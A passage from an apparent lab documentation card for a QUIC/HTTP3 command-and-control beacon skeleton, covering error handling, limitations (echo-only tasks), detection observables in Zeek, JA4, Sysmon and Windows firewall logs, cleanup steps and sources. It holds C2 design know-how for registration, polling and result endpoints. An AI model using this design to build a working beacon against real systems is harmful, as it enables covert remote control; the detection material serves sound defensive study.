| `429`/`503` 或 `E_RATE_LIMIT`/`E_INTERNAL` | 同上退避重试 | 2（达上限） | `E_RATE_LIMIT`/`E_INTERNAL` |
| `401`/`E_AUTH`/`E_PERM` | 不重试，立即退出 | 4 | `E_AUTH`/`E_PERM` |
| `/register` 响应无合法 `v`/`sid` | 不重试，立即退出 | 3 | `E_VERIFY` |
| `/poll` 返回 204 | 正常空轮，按间隔休眠 | — | `poll.empty`，`rc=0` |
| `/poll` 200 响应非合法信封、多分片或 `sid` 不匹配 | 不重试，立即退出 | 3 或 1 | `E_JSON`/`E_VERSION`/`E_TYPE`/`E_FRAG`/`E_ARG` |
| `/poll` 返回 404 | 立即退出（本骨架不自动清除 `sid` 重注册） | 1 | `E_NOT_FOUND` |
| `/result` 返回 404/409/413 或 `E_AUTH`/`E_PERM` 之外的错误 | 记 `result.rejected` 告警并继续轮询 | — | 对应短码 |
| 响应体超过 `<MAX_FRAME>` | 断开当前请求并记帧错误 | 3 | `E_FRAME` |
| Ctrl+C / SIGTERM | 休眠或退避的可中断等待退出并清理传输 | 0 | `beacon.stop` |

保留的差异与边界（按 D03 第 8.3 节写明）：

- 清单行写“RoundTripper 发 GET/POST”，D04 定义 `/poll`、`/result` 均为 `POST`；本卡 GET 仅用于 `<URI>/healthz` 传输探针，任务收发仍按 D04 用 `POST <URI>/poll` 与 `POST <URI>/result`；`/register` 使用 D04 第 3 节独立 JSON 对象而不是信封。
- 任务处理只内置 `echo`，其他命令返回 `rc=1`、`err=E_ARG`，不创建进程；`/poll` 的 `task` 只接受 `seq=0`、`total=1`、`enc="json"` 单分片，多分片与重组留给分片专项卡。
- Go 路径不支持自定义 `<ALPN>`（`http3.Transport` 按 HTTP/3 固定 `h3`）；自定义 ALPN 须走 C/MsQuic 路径且服务端同步配置。
- C 路径不实现 QPACK 与完整 HTTP/3 帧状态机；`QUIC_SETTINGS` 字段名与 `MsQuicClose` 等原型以本机 msquic 2.x 头文件为准，未编译核对。
- `<ALPN>` 为需求行指定的卡级占位符，不在 D02 第 2 节固定占位符表中；合并入库时按 D02 第 7 节同步登记 D02 与术语表。
## 对应检测观测

以下为按官方文档与库内检测资料整理的观测点；本卡未在真实网络或 EDR 下采集，具体规则命中与误报需在隔离靶场核对后回填。

- Zeek 连接层 `conn.log`：同一主机到 UDP 443 的周期流，字段 `ts`、`uid`、`id.orig_h`、`id.orig_p`、`id.resp_h`、`id.resp_p=443`、`proto=udp`、`service=quic`、`duration`、`orig_bytes`、`resp_bytes`、`orig_pkts`、`resp_pkts`；周期近似 `<BEACON_INTERVAL> × (1 ± <JITTER>/100)`，重连或 NAT 重绑定时五元组可能变化，用 `uid` 与初始 DCID 关联。见 [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)（§1 观测层次总表）与 [Sysmon 日志采集](../../../../检测响应/Sysmon日志采集/README.md)。
- Zeek 6.1+ `quic.log`：字段 `version`、`client_initial_dcid`、`server_scid`、`server_name`（从 QUIC Initial ClientHello 提取的 SNI）、`client_protocol`（ALPN 扩展首项，本卡为 `h3`）、`history`（如 `ISisH`）、`id.resp_p=443`。QUIC Initial 包只做完整性保护、不加密 ClientHello，因此 SNI 与 ALPN 在网络侧明文可见；自建自签证书与固定 ALPN 使 `server_name`/`client_protocol` 长期恒定。见 [Zeek 官方手册：quic.log 阅读稿](../../../网络检测工程/Zeek官方手册/阅读/logs/quic.md) 与 [上游原文 logs/quic.rst](../../../网络检测工程/Zeek官方手册/上游原文/logs/quic.rst)。
- JA4/QUIC 指纹与协议细节：JA4 a 段以 `q`（QUIC）或 `t`（TCP/TLS）前缀开头，含版本、`d/i`（有无 SNI）、cipher 数与扩展数、ALPN 首末项，b/c 段为排序后的哈希摘要；Go `crypto/tls` 与 MsQuic（Schannel/OpenSSL）产生不同指纹，且均不同于浏览器。可结合 Initial DCID 长度、初始包大小、传输参数组合与周期字节量做关联，不能用单一 JA4 哈希当作本卡固定指纹。见 [JA3 与 JA4 指纹构造注释](../../C2流量与协议特征/拆解注释/JA3与JA4指纹构造注释.md) 与 [QUIC 传输与流控边界检测映射](../../../../Web安全/HTTP协议/QUIC传输与流控边界/检测映射.md)。
- 主机与防火墙审计：Sysmon 事件 ID 3（NetworkConnect）只记录 TCP 连接，**不覆盖 UDP**，因此不能依赖它发现 QUIC beacon；须启用 Windows 防火墙日志（`%systemroot%\System32\LogFiles\Firewall\pfirewall.log`，`action`、`protocol=UDP`、`src-ip`、`dst-ip`、`src-port`、`dst-port=443`、`size`）或审计策略「审核筛选平台连接」产生的 Security 事件 5156（允许）/5157（阻止），字段含 `Application`、`Direction`、`Protocol=17`、`SourceAddress`、`SourcePort`、`DestAddress`、`DestPort=443`、`ProcessID`。进程侧可辅以 Sysmon 1（ProcessCreate）、7（ImageLoad，加载 `msquic.dll`/Go 运行时的模块特征）；DNS 侧在 `<C2_HOST>` 为域名时出现 Sysmon 22（DnsQuery）的 `QueryName`/`QueryResults`。见 [控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)。
- 服务端与应用日志：按 D04 日志，`register.ok` 在启动或会话失效后出现一次，`poll.empty`/`poll.task` 按周期出现，`result.ok` 仅在任务后；异常集中表现为 `401 E_AUTH`、证书/SAN 错误与 ALPN 不匹配握手失败。本卡自产 JSON Lines 的 `event`、`rc`、`err` 仅用于排查，不是系统遥测。
- ATT&CK：T1071.001（Application Layer Protocol: Web Protocols，`https://attack.mitre.org/techniques/T1071/001/`，命令与控制战术）；库内专门的 ATT&CK 技术映射条目：**写卡时回填**。可衔接材料：[C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)、[Sysmon 日志采集](../../../../检测响应/Sysmon日志采集/README.md)、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)、[QUIC 传输与流控边界检测映射](../../../../Web安全/HTTP协议/QUIC传输与流控边界/检测映射.md)。
## 清理与回滚

- 停止程序：前台运行时按 Ctrl+C 或发送 SIGTERM，Go 路径在休眠/退避的可中断等待中置停止标志并调用 `tr.Close()`、`client.CloseIdleConnections()` 后退出 0；MsQuic 路径按 `ConnectionShutdown` → 等 `SHUTDOWN_COMPLETE` → `ConnectionClose` → `ConfigurationClose` → `RegistrationClose` → `MsQuicClose` 收尾。残留进程用 `taskkill /IM quic_beacon.exe /F` 或 `pkill -f quic_beacon` 结束，并用 `tasklist`/`ps` 确认无残留。
- 删除产物与临时文件：编译产物（`quic_beacon`、`quic_beacon.exe`、`QUIC_MsQuic_skeleton.obj`）、`go.sum`/本地 `go.mod`（若为试验创建）、运行日志 `<LOG_FILE>` 与临时 `cskf.json`；确认仓库与工作目录只留本卡 Markdown 与源码文本，无二进制。
- 清除凭据与 TLS 实验材料：执行 `unset CSKF_AUTH_TOKEN`（PowerShell `Remove-Item Env:CSKF_AUTH_TOKEN`），在自建服务端轮换或吊销测试令牌；若曾设 `CSKF_INSECURE=true` 或 `--allow-insecure`，确认未写入任何持久配置、镜像或构建脚本；删除自签测试 CA/服务端证书/私钥文件，若导入过测试机信任库则从“受信任的根证书颁发机构”移除对应测试证书（或直接销毁测试虚拟机快照）。
- 恢复网络策略：删除为 UDP 443 出站/入站临时添加的防火墙放行规则，恢复原防火墙与 WFP 审计配置；确认自建服务端已停止且 UDP 443 不再监听。
- 复验：`--selftest` 只读模式仅校验配置，不产生网络流量；检查 `CSKF_AUTH_TOKEN` 在新会话中不存在、编译产物已清除、UDP 443 无本卡流量、日志中不含 `Authorization` 头或令牌原文。
## 来源与许可
### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界；取得日期 2026-12-22。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求；取得日期 2026-12-22。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符、配置注入、日志字段、退出码与短码、允许依赖基线；版本 2026-12-22 修订；取得日期 2026-12-22；许可 MIT。
- [协议与帧格式约定](../协议与帧格式约定.md)（R-C2X-D03）：信封字段、`enc`、分片与短码；版本 2026-12-22；取得日期 2026-12-22；许可 MIT。
- [server/API契约.md](../server/API契约.md)（R-C2X-D04）：`/register`、`/poll`、`/result`、`/healthz` 的端点、鉴权与状态码；取得日期 2026-12-22。
- [控制通道与远程任务代码卡 README](../README.md) 与 [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-54 清单行与交付约定；取得日期 2026-12-22。
- [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)、[JA3 与 JA4 指纹构造注释](../../C2流量与协议特征/拆解注释/JA3与JA4指纹构造注释.md)、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[Zeek 官方手册：quic.log](../../../网络检测工程/Zeek官方手册/阅读/logs/quic.md)、[QUIC 传输与流控边界检测映射](../../../../Web安全/HTTP协议/QUIC传输与流控边界/检测映射.md)：检测与机制衔接资料，仅作相对链接，未复制其内容。
### 官方文档与标准（原始地址与版本）

| 标题 | 发布者 | 原始地址 | 版本 | 取得日期 | 许可 |
| --- | --- | --- | --- | --- | --- |
| RFC 9000: QUIC: A UDP-Based Multiplexed and Secure Transport | IETF | <https://www.rfc-editor.org/rfc/rfc9000.html> | RFC 9000（2021-05） | 2026-12-22 | IETF Trust 版权与 BSD 许可条款 |
| RFC 9001: Using TLS to Secure QUIC | IETF | <https://www.rfc-editor.org/rfc/rfc9001.html> | RFC 9001（2021-05） | 2026-12-22 | IETF Trust 版权与 BSD 许可条款 |
| RFC 9114: HTTP/3 | IETF | <https://www.rfc-editor.org/rfc/rfc9114.html> | RFC 9114（2022-06） | 2026-12-22 | IETF Trust 版权与 BSD 许可条款 |
| quic-go 文档与 `http3.Transport` | quic-go authors | <https://pkg.go.dev/github.com/quic-go/quic-go/http3> | v0.4x（本卡写 v0.47.0，实际版本待复核） | 2026-12-22 | MIT |
| MsQuic API 参考（`MsQuicOpen2`、`QUIC_CREDENTIAL_CONFIG`、回调事件） | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/msquic/> | msquic 2.x（具体小版本待核实） | 2026-12-22 | MIT（MsQuic 项目） |
| Sysmon 事件（ID 3 NetworkConnect、1、7、22） | Microsoft | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events> | 当前在线文档 | 2026-12-22 | Microsoft 文档许可 |
| Windows 筛选平台审计事件 5156/5157 | Microsoft | <https://learn.microsoft.com/en-us/windows/security/threat-protection/auditing/event-5156> | 当前在线文档 | 2026-12-22 | Microsoft 文档许可 |
| Zeek `quic.log` 文档 | The Zeek Project | <https://docs.zeek.org/en/master/logs/quic.html> | Zeek 6.1+ 引入；库内归档提交 `a30a11fb6da620d61a8722d57a7f4ae8a73566f8` | 2026-12-22 | CC BY 4.0 |
| MITRE ATT&CK: T1071.001 Application Layer Protocol: Web Protocols | The MITRE Corporation | <https://attack.mitre.org/techniques/T1071/001/> | 在线版本 | 2026-12-22 | CC BY-SA 4.0 |

上表外部官方页面按本卡编写日期登记原始地址与取得日期；本轮为静态撰写，未联网抓取新增页面，版本小号与精确字段名列为待复核项，库内已归档材料的版本与许可以上表所列库内文件为准。
### 许可

本卡源码、文字与配置为项目原创补写内容，采用 MIT 许可，编写日期 2026-12-22。RFC 文档归 IETF 与 IETF Trust 所有，Microsoft 文档与 MsQuic 归 Microsoft 所有，Zeek 文档归 The Zeek Project 所有，ATT&CK 归 The MITRE Corporation 所有，第三方组件的使用与分发遵守其各自原许可。示例中的 `sid`、`tid`、令牌、时间戳、主机名与证书域名均为虚构测试值；文中不含真实 C2 地址、真实令牌、凭据与密钥，未提交二进制。
